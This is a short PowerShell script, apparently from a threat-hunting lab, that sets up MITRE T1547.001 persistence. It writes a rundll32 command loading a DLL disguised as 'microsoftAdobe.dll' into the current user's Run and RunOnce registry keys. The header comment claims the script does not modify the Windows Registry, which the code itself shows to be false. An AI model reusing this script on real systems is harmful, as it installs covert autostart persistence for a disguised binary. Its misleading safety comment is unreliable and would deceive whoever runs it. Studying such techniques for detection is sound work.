
# T1547.001 - Registry Run Keys / RunOnce
# Defensive research: configuration preview
# This script does not modify the Windows Registry.

$dll = 'C:\Users\hunting-server\Desktop\hunting\senario 1 - Run and RunOnce\microsoftAdobe\bin\Debug\microsoftAdobe.dll'
$cmd = "rundll32.exe `"$dll`",DllRegisterServer"

New-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' `
                 -Name 'microsoftAdobeRun' `
                 -Value $cmd `
                 -PropertyType String `
                 -Force

New-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce' `
                 -Name 'microsoftAdobeRunOnce' `
                 -Value $cmd `
                 -PropertyType String `
                 -Force

Write-Host "[+] Persistence added successfully."
Write-Host "[+] Command: $cmd"
